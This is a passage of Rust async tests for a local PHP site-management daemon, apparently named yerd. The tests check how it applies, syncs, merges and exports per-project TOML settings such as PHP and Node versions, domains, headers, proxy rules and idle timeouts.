        php_cli(&state, "8.4");
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", Some("name = \"acme\"\n"));
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        ok(handle_mutation(
            Request::SetPhp {
                name: "foo".into(),
                version: "8.4".parse().unwrap(),
            },
            &state,
        )
        .await);

        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let site = site_of(&state, "acme").await;
        assert_eq!(site.kind(), SiteKind::Linked);
        assert_eq!(site.php(), "8.4".parse().unwrap());

        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded);
        assert_eq!(
            log,
            vec![
                "unchanged: site acme".to_owned(),
                "done: 0 applied, 1 unchanged, 0 warning(s), 0 failed".to_owned()
            ]
        );
    }

    #[tokio::test]
    async fn apply_warns_on_a_domain_owned_elsewhere() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let other = project(tmp.path(), "blog", None);
        link_site(&state, "blog", &other).await;
        ok(handle_mutation(
            Request::AddDomain {
                name: "blog".into(),
                domain: "shared.test".into(),
            },
            &state,
        )
        .await);
        let dir = project(tmp.path(), "acme", Some("domains = [\"shared\"]\n"));
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.iter()
                .any(|l| l.starts_with(WARNING_PREFIX) && l.contains("shared.test")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_restores_a_declared_but_suppressed_apex() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some("domains = [\"acme\"]\n"));
        link_site(&state, "acme", &dir).await;
        ok(handle_mutation(add_domain("corp.acme.test"), &state).await);
        ok(handle_mutation(
            Request::RemoveDomain {
                name: "acme".into(),
                domain: "acme.test".into(),
            },
            &state,
        )
        .await);
        assert!(
            snapshot(&state, &site_of(&state, "acme").await)
                .await
                .apex_suppressed
        );
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.contains(&"applied: domain acme.test".to_owned()),
            "{log:?}"
        );
        assert!(
            !snapshot(&state, &site_of(&state, "acme").await)
                .await
                .apex_suppressed
        );
    }

    #[tokio::test]
    async fn apply_fails_a_missing_legacy_php() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "old", Some("php = \"7.4\"\n"));
        let (job, log, error) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Failed);
        assert_eq!(error.as_deref(), Some("1 item(s) could not be applied"));
        assert!(
            log.iter()
                .any(|l| l.starts_with(FAILED_PREFIX) && l.contains("--legacy")),
            "{log:?}"
        );
        assert!(state.router.read().await.get("old").is_some());
    }

    /// A French daemon still starts each job-log line with the untranslated
    /// `warning:`/`failed:` wire prefixes; only the text after them is French.
    #[tokio::test]
    async fn apply_in_french_keeps_the_wire_prefixes() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        state.language.set(yerd_core::Language::Fr);
        let other = project(tmp.path(), "blog", None);
        link_site(&state, "blog", &other).await;
        ok(handle_mutation(
            Request::AddDomain {
                name: "blog".into(),
                domain: "shared.test".into(),
            },
            &state,
        )
        .await);
        let dir = project(
            tmp.path(),
            "acme",
            Some("php = \"7.4\"\ndomains = [\"shared\"]\n"),
        );
        let (job, log, error) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Failed, "{log:?}");
        assert_eq!(error.as_deref(), Some("1 élément n'a pas pu être appliqué"));
        assert!(
            log.iter()
                .any(|l| l.strip_prefix(WARNING_PREFIX).is_some_and(|rest| rest
                    .contains("domaine shared.test")
                    && rest.ends_with("; ignoré"))),
            "{log:?}"
        );
        assert!(
            log.iter().any(|l| l
                .strip_prefix(FAILED_PREFIX)
                .is_some_and(|rest| rest.contains("est une version ancienne"))),
            "{log:?}"
        );
        assert!(log.iter().any(|l| l.starts_with("terminé : ")), "{log:?}");
    }

    #[tokio::test]
    async fn apply_services_warn_on_mismatch_and_fail_offline() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let redis = yerd_services::version::server_path(
            &state.dirs,
            "redis",
            "valkey-server",
            &"7.2.4".parse().unwrap(),
        );
        std::fs::create_dir_all(redis.parent().unwrap()).unwrap();
        std::fs::write(&redis, b"#!fake").unwrap();
        let dir = project(
            tmp.path(),
            "acme",
            Some("[services]\nmysql = \"8.4\"\nredis = \"8\"\n"),
        );
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Failed, "{log:?}");
        assert!(
            log.iter()
                .any(|l| l.starts_with(FAILED_PREFIX) && l.contains("mysql")),
            "{log:?}"
        );
        assert!(
            log.iter().any(|l| l.starts_with(WARNING_PREFIX)
                && l.contains("redis 7.2.4")
                && l.contains("change-version")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_services_judge_the_selected_version_not_any_on_disk() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        for version in ["7.2.4", "8.0.1"] {
            let bin = yerd_services::version::server_path(
                &state.dirs,
                "redis",
                "valkey-server",
                &version.parse().unwrap(),
            );
            std::fs::create_dir_all(bin.parent().unwrap()).unwrap();
            std::fs::write(&bin, b"#!fake").unwrap();
        }
        state.config.lock().await.services.instances.insert(
            "redis".to_owned(),
            yerd_config::ServiceInstance {
                version: Some("7.2.4".to_owned()),
                ..yerd_config::ServiceInstance::default()
            },
        );
        let dir = project(tmp.path(), "acme", Some("[services]\nredis = \"8\"\n"));
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.iter().any(|l| l.starts_with(WARNING_PREFIX)
                && l.contains("redis 7.2.4 is installed")
                && l.contains("change-version")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_checks_extensions_without_changing_anything() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.3");
        let dir = project(
            tmp.path(),
            "acme",
            Some("extensions = [\"core\", \"redis\", \"xdebug\"]\n"),
        );
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.contains(&"unchanged: extension core".to_owned()),
            "{log:?}"
        );
        assert!(
            log.iter()
                .any(|l| l.starts_with(WARNING_PREFIX) && l.contains("php ext add")),
            "{log:?}"
        );
        assert!(
            log.iter()
                .any(|l| l.starts_with(WARNING_PREFIX) && l.contains("yerd xdebug on 8.3")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn start_apply_validates_synchronously() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let empty = project(tmp.path(), "empty", None);
        let resp = start_apply(empty.clone(), None, None, state.clone()).await;
        assert_eq!(code_of(&resp), ErrorCode::NotFound);

        let resp = start_apply(empty.clone(), Some("nope = 1".into()), None, state.clone()).await;
        assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid);
        assert!(!empty.join(PROJECT_FILE_NAME).exists());

        let existing = project(tmp.path(), "existing", Some("secure = true\n"));
        let resp = start_apply(
            existing.clone(),
            Some("secure = false\n".into()),
            None,
            state.clone(),
        )
        .await;
        assert_eq!(code_of(&resp), ErrorCode::AlreadyExists);
        assert_eq!(
            std::fs::read_to_string(existing.join(PROJECT_FILE_NAME)).unwrap(),
            "secure = true\n"
        );
    }

    #[tokio::test]
    async fn start_apply_writes_the_wizard_contents_first() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "fresh", None);
        let prepared = prepare(&dir, Some("name = \"shop\"\n".into()), None, &state)
            .await
            .unwrap();
        assert_eq!(prepared.name, "shop");
        let written = std::fs::read_to_string(prepared.dir.join(PROJECT_FILE_NAME)).unwrap();
        assert!(written.contains("name = \"shop\""), "{written}");
    }

    #[test]
    #[allow(clippy::too_many_lines)]
    fn sync_target_maps_each_synced_request() {
        let rule =
            |url: &str| ProxyRule::new("/app", UpstreamTarget::from_url_str(url).unwrap()).unwrap();
        let cases: Vec<(Request, Option<(&str, SyncChange)>)> = vec![
            (
                Request::SetPhp {
                    name: "Acme".into(),
                    version: "8.4".parse().unwrap(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::Php("8.4".parse().unwrap())),
                )),
            ),
            (
                Request::SetSecure {
                    name: "acme".into(),
                    secure: false,
                },
                Some(("acme", SyncChange::Delta(SyncDelta::Secure(false)))),
            ),
            (
                Request::AddDomain {
                    name: "acme".into(),
                    domain: "api.acme.test".into(),
                },
                Some(("acme", SyncChange::AddDomain("api.acme.test".into()))),
            ),
            (
                Request::RemoveDomain {
                    name: "acme".into(),
                    domain: "api.acme.test".into(),
                },
                Some(("acme", SyncChange::RemoveDomain("api.acme.test".into()))),
            ),
            (
                Request::ResetDomains {
                    name: "acme".into(),
                },
                Some(("acme", SyncChange::Delta(SyncDelta::ResetDomains))),
            ),
            (
                Request::SetResponseHeader {
                    site: "acme".into(),
                    name: "X-A".into(),
                    value: "1".into(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::SetHeader(
                        ResponseHeader::new("X-A", "1").unwrap(),
                    )),
                )),
            ),
            (
                Request::RemoveResponseHeader {
                    site: "acme".into(),
                    name: "X-A".into(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::RemoveHeader("X-A".into())),
                )),
            ),
            (
                Request::AddProxyRule {
                    site: "acme".into(),
                    prefix: "/app".into(),
                    url: "http://127.0.0.1:3000".into(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::SetRule(rule("http://127.0.0.1:3000"))),
                )),
            ),
            (
                Request::UpdateProxyRule {
                    site: "acme".into(),
                    prefix: "/app".into(),
                    url: "http://127.0.0.1:4000".into(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::SetRule(rule("http://127.0.0.1:4000"))),
                )),
            ),
            (
                Request::RemoveProxyRule {
                    site: "acme".into(),
                    prefix: "/app".into(),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::RemoveRule("/app".into())),
                )),
            ),
            (
                Request::SetNodeVersion {
                    version: "22".into(),
                    site: Some("acme".into()),
                },
                Some((
                    "acme",
                    SyncChange::Delta(SyncDelta::Node(Some("22".into()))),
                )),
            ),
            (
                Request::ClearNodeVersion {
                    site: "acme".into(),
                },
                Some(("acme", SyncChange::Delta(SyncDelta::Node(None)))),
            ),
            (
                Request::ClearPhp {
                    name: "acme".into(),
                },
                Some(("acme", SyncChange::Delta(SyncDelta::ClearPhp))),
            ),
            (
                Request::Link {
                    name: "acme".into(),
                    path: PathBuf::from("/p"),
                },
                None,
            ),
            (
                Request::Unlink {
                    name: "acme".into(),
                },
                None,
            ),
            (
                Request::SetPrimaryDomain {
                    name: "acme".into(),
                    domain: "corp.acme.test".into(),
                },
                Some(("acme", SyncChange::AddDomain("corp.acme.test".into()))),
            ),
            (
                Request::SetNodeVersion {
                    version: "22".into(),
                    site: None,
                },
                None,
            ),
        ];
        let idle = |minutes| Some(("acme", SyncChange::Delta(SyncDelta::IdleTimeout(minutes))));
        let settings = [
            (
                process_settings(Some(60), None, false, false),
                idle(Some(60)),
            ),
            (
                process_settings(Some(60), Some(true), false, false),
                idle(Some(60)),
            ),
            (process_settings(None, None, true, false), idle(None)),
            (process_settings(Some(60), None, true, false), idle(None)),
            (process_settings(None, Some(true), true, false), idle(None)),
            (process_settings(None, Some(true), false, false), None),
            (process_settings(None, None, false, true), None),
        ];
        for (req, want) in cases.into_iter().chain(settings) {
            let want = want.map(|(site, change)| (site.to_owned(), change));
            assert_eq!(sync_target(&req), want, "{req:?}");
        }
    }

    async fn synced_site(tmp: &Path, contents: Option<&str>) -> (Arc<DaemonState>, PathBuf) {
        let state = Arc::new(state_in(tmp));
        let dir = project(tmp, "acme", contents);
        link_site(&state, "acme", &dir).await;
        (state, dir)
    }

    fn committed_text(dir: &Path) -> String {
        std::fs::read_to_string(dir.join(PROJECT_FILE_NAME)).unwrap()
    }

    fn write_local(dir: &Path, text: &str) {
        std::fs::write(dir.join(LOCAL_PROJECT_FILE_NAME), text).unwrap();
    }

    fn local_text(dir: &Path) -> String {
        std::fs::read_to_string(dir.join(LOCAL_PROJECT_FILE_NAME)).unwrap()
    }

    fn local_of(dir: &Path) -> Option<LocalFile> {
        LocalFile::load(&dir.join(LOCAL_PROJECT_FILE_NAME)).unwrap()
    }

    fn parse_local(text: &str) -> LocalFile {
        LocalFile::from_toml(text).unwrap()
    }

    async fn send(state: &Arc<DaemonState>, req: Request) {
        ok(crate::ipc_server::respond(req, state).await);
    }

    fn set_php(version: &str) -> Request {
        Request::SetPhp {
            name: "acme".into(),
            version: version.parse().unwrap(),
        }
    }

    fn process_settings(
        idle_timeout_minutes: Option<u32>,
        wake_on_shared: Option<bool>,
        reset_idle_timeout: bool,
        reset_wake_on_shared: bool,
    ) -> Request {
        Request::SetSiteProcessSettings {
            site: "acme".into(),
            idle_timeout_minutes,
            wake_on_shared,
            reset_idle_timeout,
            reset_wake_on_shared,
        }
    }

    fn set_idle(minutes: u32) -> Request {
        process_settings(Some(minutes), None, false, false)
    }

    fn reset_idle() -> Request {
        process_settings(None, None, true, false)
    }

    fn add_domain(domain: &str) -> Request {
        Request::AddDomain {
            name: "acme".into(),
            domain: domain.into(),
        }
    }

    #[tokio::test]
    async fn sync_updates_only_the_changed_key() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "php = \"8.3\"\nsecure = true\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        send(&state, set_php("8.4")).await;
        assert_eq!(committed_text(&dir), text);
        assert_eq!(local_of(&dir), Some(parse_local("php = \"8.4\"")));
    }

    #[tokio::test]
    async fn sync_never_creates_a_file() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), None).await;
        send(&state, set_php("8.4")).await;
        assert!(!dir.join(PROJECT_FILE_NAME).exists());
        assert!(!dir.join(LOCAL_PROJECT_FILE_NAME).exists());
    }

    #[tokio::test]
    async fn sync_leaves_an_invalid_or_non_regular_file_alone() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("colour = \"blue\"\n")).await;
        let file = dir.join(PROJECT_FILE_NAME);
        send(&state, set_php("8.4")).await;
        assert_eq!(committed_text(&dir), "colour = \"blue\"\n");
        assert_eq!(local_of(&dir), None);

        std::fs::remove_file(&file).unwrap();
        std::fs::create_dir(&file).unwrap();
        send(&state, set_php("8.2")).await;
        assert!(file.is_dir());
        assert_eq!(local_of(&dir), None);

        std::fs::remove_dir(&file).unwrap();
        std::fs::write(&file, "php = \"8.3\"\n").unwrap();
        write_local(&dir, "colour = \"blue\"\n");
        send(&state, set_php("8.4")).await;
        assert_eq!(committed_text(&dir), "php = \"8.3\"\n");
        assert_eq!(local_text(&dir), "colour = \"blue\"\n");
    }

    #[tokio::test]
    async fn sync_skips_the_apex_and_keeps_declared_domains() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "domains = [\"declared.acme\"]\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        send(&state, add_domain("acme.test")).await;
        assert_eq!(local_of(&dir), None);

        send(&state, add_domain("api.acme.test")).await;
        assert_eq!(committed_text(&dir), text);
        assert_eq!(
            local_of(&dir),
            Some(parse_local("domains = [\"api.acme\"]"))
        );
    }

    #[tokio::test]
    async fn sync_adds_a_new_primary_domain_but_not_the_apex() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("")).await;
        for domain in ["corp.acme.test", "acme.test"] {
            send(
                &state,
                Request::SetPrimaryDomain {
                    name: "acme".into(),
                    domain: domain.into(),
                },
            )
            .await;
        }
        assert_eq!(committed_text(&dir), "");
        assert_eq!(
            local_of(&dir),
            Some(parse_local("domains = [\"corp.acme\"]"))
        );
    }

    #[tokio::test]
    async fn sync_writes_the_typed_node_selector() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("")).await;
        node_release(&state, "22.11.0");
        send(
            &state,
            Request::SetNodeVersion {
                version: "22".into(),
                site: Some("acme".into()),
            },
        )
        .await;
        assert_eq!(committed_text(&dir), "");
        assert_eq!(local_of(&dir), Some(parse_local("node = \"22\"")));
    }

    #[tokio::test]
    async fn sync_records_idle_timeout_changes_and_resets() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "idle_timeout = 30\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        let steps = [
            (set_idle(60), "idle_timeout = 60"),
            (set_idle(30), ""),
            (reset_idle(), "[removed]\nidle_timeout = true"),
        ];
        for (req, want) in steps {
            send(&state, req).await;
            assert_eq!(local_of(&dir), Some(parse_local(want)));
            assert_eq!(committed_text(&dir), text);
        }
        let before = local_text(&dir);
        send(&state, process_settings(None, Some(true), false, false)).await;
        assert_eq!(local_text(&dir), before);
        assert_eq!(committed_text(&dir), text);
    }

    #[tokio::test]
    async fn sync_removes_only_the_named_header() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "[headers]\nX-A = \"1\"\nX-B = \"2\"\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        for name in ["X-A", "X-B"] {
            send(
                &state,
                Request::SetResponseHeader {
                    site: "acme".into(),
                    name: name.into(),
                    value: "1".into(),
                },
            )
            .await;
        }
        send(
            &state,
            Request::RemoveResponseHeader {
                site: "acme".into(),
                name: "x-a".into(),
            },
        )
        .await;
        assert_eq!(committed_text(&dir), text);
        assert_eq!(
            local_of(&dir),
            Some(parse_local(
                "[headers]\nX-B = \"1\"\n[removed]\nheaders = [\"X-A\"]"
            ))
        );
    }

    #[tokio::test]
    async fn sync_skips_an_unchanged_model() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("php = \"8.3\"\n")).await;
        let file = dir.join(LOCAL_PROJECT_FILE_NAME);
        send(&state, set_php("8.4")).await;
        let written = std::fs::read(&file).unwrap();
        let mtime = std::fs::metadata(&file).unwrap().modified().unwrap();
        tokio::time::sleep(Duration::from_millis(20)).await;
        send(&state, set_php("8.4")).await;
        assert_eq!(std::fs::read(&file).unwrap(), written);
        assert_eq!(std::fs::metadata(&file).unwrap().modified().unwrap(), mtime);
    }

    #[tokio::test]
    async fn sync_skips_a_parked_twin_of_a_linked_site() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", Some("php = \"8.3\"\n"));
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        link_site(&state, "acme", &dir).await;
        send(
            &state,
            Request::SetPhp {
                name: "foo".into(),
                version: "8.4".parse().unwrap(),
            },
        )
        .await;
        assert_eq!(local_of(&dir), None);
        send(&state, set_php("8.2")).await;
        assert_eq!(committed_text(&dir), "php = \"8.3\"\n");
        assert_eq!(local_of(&dir), Some(parse_local("php = \"8.2\"")));
    }

    fn header_pairs(headers: &[ResponseHeader]) -> Vec<(&str, &str)> {
        headers.iter().map(|h| (h.name(), h.value())).collect()
    }

    #[tokio::test]
    async fn apply_merges_local_values_over_the_committed_file() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.3");
        node_release(&state, "22.11.0");
        let dir = project(tmp.path(), "checkout", Some(FULL));
        write_local(
            &dir,
            "php = \"8.3\"\ndomains = [\"api.acme\"]\n[headers]\nx-frame-options = \"SAMEORIGIN\"\n\
             X-Local = \"1\"\n[proxy_rules]\n\"/app\" = \"http://127.0.0.1:4000\"\n",
        );
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let site = site_of(&state, "acme").await;
        assert_eq!(site.php(), "8.3".parse().unwrap());
        assert!(site.secure());
        let snap = snapshot(&state, &site).await;
        let domains: Vec<&str> = snap.domains_added.iter().map(Domain::as_str).collect();
        assert_eq!(domains, vec!["admin.acme", "api.acme"]);
        assert_eq!(
            header_pairs(&snap.headers),
            vec![("x-frame-options", "SAMEORIGIN"), ("X-Local", "1")]
        );
        let rules: Vec<String> = snap
            .proxy_rules
            .iter()
            .map(|r| format!("{} {}", r.prefix(), r.target()))
            .collect();
        assert_eq!(rules, vec!["/app http://127.0.0.1:4000"]);
        assert_eq!(snap.node_pref.as_deref(), Some("22.11.0"));
        assert_eq!(committed_text(&dir), FULL);
    }

    #[tokio::test]
    async fn apply_skips_entries_the_local_file_removes() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.4");
        let dir = project(tmp.path(), "checkout", Some(FULL));
        write_local(
            &dir,
            "[removed]\nnode = true\ndomains = [\"admin.acme\"]\n\
             headers = [\"x-frame-options\"]\nproxy_rules = [\"/app\"]\n",
        );
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let snap = snapshot(&state, &site_of(&state, "acme").await).await;
        assert_eq!(snap.php, "8.4".parse().unwrap());
        assert!(snap.secure);
        assert!(snap.domains_added.is_empty(), "{snap:?}");
        assert!(snap.headers.is_empty(), "{snap:?}");
        assert!(snap.proxy_rules.is_empty(), "{snap:?}");
        assert_eq!(snap.node_pref, None);
    }

    #[tokio::test]
    async fn apply_uses_the_local_idle_timeout_or_skips_a_removed_one() {
        for (local, want) in [
            ("idle_timeout = 60\n", 60),
            ("[removed]\nidle_timeout = true\n", 5),
        ] {
            let tmp = tempfile::tempdir().unwrap();
            let (state, dir) = synced_site(tmp.path(), Some("idle_timeout = 30\n")).await;
            ok(handle_mutation(set_idle(5), &state).await);
            write_local(&dir, local);
            let (job, log, _) = apply(&state, &dir).await;
            assert_eq!(job, JobState::Succeeded, "{log:?}");
            let snap = snapshot(&state, &site_of(&state, "acme").await).await;
            assert_eq!(snap.idle_timeout_override, Some(want), "{local:?}");
        }
    }

    #[tokio::test]
    async fn an_invalid_local_file_refuses_the_apply_and_changes_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        for (index, bad) in [
            "colour = \"blue\"\n",
            "[[processes]]\nname = \"a\"\ncommand = \"x\"\n",
            "[removed]\ndomains = [\"admin.acme.test\"]\n",
        ]
        .into_iter()
        .enumerate()
        {
            for committed in [Some("secure = true\n"), None] {
                let name = format!("site{index}-{}", committed.is_some());
                let dir = project(tmp.path(), &name, committed);
                write_local(&dir, bad);
                let contents = committed.is_none().then(|| "secure = true\n".to_owned());
                let resp = start_apply(dir.clone(), contents, None, state.clone()).await;
                assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid, "{bad:?}");
                let Response::Error { message, .. } = resp else {
                    panic!("expected an error");
                };
                assert!(message.contains(LOCAL_PROJECT_FILE_NAME), "{message}");
                assert_eq!(dir.join(PROJECT_FILE_NAME).exists(), committed.is_some());
                assert_eq!(local_text(&dir), bad);
                assert!(find_site_for_dir(&state, &dir).await.is_none());
            }
        }
    }

    #[tokio::test]
    async fn a_local_file_alone_is_not_a_project_file() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", None);
        write_local(&dir, "secure = true\n");
        let resp = start_apply(dir, None, None, state).await;
        assert_eq!(code_of(&resp), ErrorCode::NotFound);
    }

    #[tokio::test]
    async fn a_leftover_local_file_wins_over_new_contents() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", None);
        write_local(&dir, "secure = false\n");
        let prepared = prepare(
            &dir,
            Some("name = \"shop\"\nsecure = true\n".into()),
            None,
            &state,
        )
        .await
        .unwrap();
        assert_eq!(prepared.file.secure, Some(false));
        assert_eq!(prepared.name, "shop");
        let written = ProjectFile::load(&dir.join(PROJECT_FILE_NAME))
            .unwrap()
            .unwrap();
        assert_eq!(written.secure, Some(true));
        assert_eq!(local_text(&dir), "secure = false\n");
    }

    #[tokio::test]
    async fn a_local_file_keeps_the_stored_process_trust() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (_, digest, _) = trust_of(draft(&dir, &state).await);
        apply_trusting(&state, &dir, digest).await;
        write_local(&dir, "secure = true\nidle_timeout = 60\n");
        let prepared = prepare(&dir, None, None, &state).await.unwrap();
        assert_eq!(prepared.trust, ProcessTrust::Stored);
        assert_eq!(prepared.file.secure, Some(true));
        assert_eq!(prepared.file.idle_timeout, Some(60));
    }

    #[tokio::test]
    async fn export_writes_local_changes_and_deletes_the_local_file() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "name = \"acme\"\ndomains = [\"api.acme\"]\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        ok(handle_mutation(add_domain("api.acme.test"), &state).await);
        send(&state, set_php("8.4")).await;
        send(&state, add_domain("new.acme.test")).await;
        send(
            &state,
            Request::RemoveDomain {
                name: "acme".into(),
                domain: "api.acme.test".into(),
            },
        )
        .await;
        assert_eq!(
            local_of(&dir),
            Some(parse_local(
                "php = \"8.4\"\ndomains = [\"new.acme\"]\n[removed]\ndomains = [\"api.acme\"]"
            ))
        );
        contents_of(export("acme", None, &state).await);
        assert_eq!(local_of(&dir), None);
        let written = ProjectFile::load(&dir.join(PROJECT_FILE_NAME))
            .unwrap()
            .unwrap();
        assert_eq!(written.php, Some("8.4".parse().unwrap()));
        let domains: Vec<&str> = written.domains.iter().map(Domain::as_str).collect();
        assert_eq!(domains, vec!["new.acme"]);
    }

    #[tokio::test]
    async fn export_keeps_a_local_node_selector() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("node = \"22\"\n")).await;
        node_release(&state, "20.18.0");
        send(
            &state,
            Request::SetNodeVersion {
                version: "20".into(),
                site: Some("acme".into()),
            },
        )
        .await;
        assert_eq!(local_of(&dir), Some(parse_local("node = \"20\"")));
        let (_, _, _, contents) = contents_of(export("acme", None, &state).await);
        assert!(contents.contains("node = \"20\"\n"), "{contents}");
        assert_eq!(local_of(&dir), None);
    }

    #[tokio::test]
    async fn export_writes_the_idle_timeout_and_drops_it_after_a_reset() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("idle_timeout = 30\n")).await;
        for (req, want) in [(set_idle(45), Some(45)), (reset_idle(), None)] {
            send(&state, req).await;
            assert!(local_of(&dir).is_some());
            contents_of(export("acme", None, &state).await);
            assert_eq!(local_of(&dir), None);
            let written = ProjectFile::load(&dir.join(PROJECT_FILE_NAME))
                .unwrap()
                .unwrap();
            assert_eq!(written.idle_timeout, want);
        }
    }

    #[tokio::test]
    async fn export_accepts_the_folder_the_site_serves() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), Some("secure = false\n")).await;
        write_local(&dir, "secure = true\n");
        contents_of(export("acme", Some(&dir), &state).await);
        assert_eq!(local_of(&dir), None);
    }

    #[tokio::test]
    async fn export_refuses_a_folder_the_site_does_not_serve() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "php = \"8.1\"\n";
        let local = "secure = true\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        let other = project(tmp.path(), "other", Some(text));
        write_local(&dir, local);
        write_local(&other, local);
        let missing = tmp.path().join("missing");
        for expected in [&other, &missing] {
            let resp = export("acme", Some(expected), &state).await;
            assert_eq!(code_of(&resp), ErrorCode::InvalidPath);
            for folder in [&dir, &other] {
                assert_eq!(committed_text(folder), text);
                assert_eq!(local_text(folder), local);
            }
        }
    }

    #[tokio::test]
    async fn export_refuses_an_invalid_local_file() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "php = \"8.1\"\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        write_local(&dir, "colour = \"blue\"\n");
        let resp = export("acme", None, &state).await;
        assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid);
        assert_eq!(committed_text(&dir), text);
        assert_eq!(local_text(&dir), "colour = \"blue\"\n");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn export_refuses_a_symlinked_local_file() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "php = \"8.1\"\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        let target = tmp.path().join("elsewhere.toml");
        std::fs::write(&target, "secure = true\n").unwrap();
        let link = dir.join(LOCAL_PROJECT_FILE_NAME);
        std::os::unix::fs::symlink(&target, &link).unwrap();
        let resp = export("acme", None, &state).await;
        assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid);
        assert_eq!(committed_text(&dir), text);
        assert!(std::fs::symlink_metadata(&link).unwrap().is_symlink());
        assert_eq!(std::fs::read_to_string(&target).unwrap(), "secure = true\n");
    }

    #[tokio::test]
    async fn export_with_only_a_local_file_replaces_it() {
        let tmp = tempfile::tempdir().unwrap();
        let (state, dir) = synced_site(tmp.path(), None).await;
        node_release(&state, "22.11.0");
        ok(crate::ipc_server::set_node_version("22", Some("acme"), &state).await);
        write_local(&dir, "node = \"22\"\n");
        contents_of(export("acme", None, &state).await);
        assert_eq!(local_of(&dir), None);
        let written = committed_text(&dir);
        assert!(written.contains("name = \"acme\""), "{written}");
        assert!(written.contains("node = \"22\"\n"), "{written}");
    }

    #[tokio::test]
    async fn services_and_extensions_stop_when_cancelled() {
